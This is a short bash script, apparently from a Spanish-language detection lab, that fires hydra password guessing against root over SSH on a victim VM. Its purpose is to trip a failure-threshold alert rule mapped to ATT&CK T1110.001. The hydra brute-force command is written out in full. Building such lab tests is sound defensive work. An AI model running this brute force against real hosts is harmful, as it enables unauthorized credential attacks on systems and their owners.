#!/usr/bin/env bash
# T-03 (T1110.001): hydra. Comando literal de docs/bitacora.md:951; lista de
# contraseñas RECONSTRUIDA (ver lab/attacks/README.md). La regla 100103
# dispara por umbral de fallos (>=5 en 60s sobre 5760), no por éxito de
# login: root está bloqueado por SSH en victima-linux (CLAUDE.md), así que
# los 10 intentos fallan todos y eso es justo lo que necesita el umbral.
set -euo pipefail
source /vagrant-attacks/lib.sh
OBJETIVO="${1:?uso: T-03.sh <ip-victima>}"
guardar_destino "$OBJETIVO"

echo "t_attack=$(date -u -Is)"
hydra -l root -P /vagrant-attacks/files/t03-passwords.txt "ssh://$OBJETIVO" || true
echo "fin=$(date -u -Is)"
